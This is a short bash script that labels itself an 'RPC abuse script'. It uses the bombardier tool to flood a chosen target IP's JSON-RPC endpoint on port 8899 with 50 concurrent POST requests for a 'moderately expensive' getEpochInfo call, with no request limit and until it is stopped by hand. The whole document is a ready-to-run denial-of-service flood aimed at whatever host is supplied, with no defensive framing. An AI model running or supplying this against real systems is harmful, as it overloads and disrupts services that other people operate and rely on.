#!/bin/bash
# RPC abuse script using bombardier

# Check for target IP
if [ -z "$1" ]; then
  echo "Usage: $0 <TARGET_IP>"
  exit 1
fi

TARGET_IP=$1
RPC_PORT=8899
URL="http://$TARGET_IP:$RPC_PORT"

# -c: Number of concurrent connections
# -n: Total number of requests
# -m: Method (POST for RPC)
# -b: Body of the request
# -H: Headers

# This simulates 50 concurrent users making requests.
# The body is a standard JSON-RPC request for a moderately expensive call.

echo "Starting RPC bombardment against $URL..."
echo "Press Ctrl+C to stop."

bombardier -c 50 -m POST -b '{"jsonrpc":"2.0","id":1, "method":"getEpochInfo"}' -H 'Content-Type: application/json' $URL
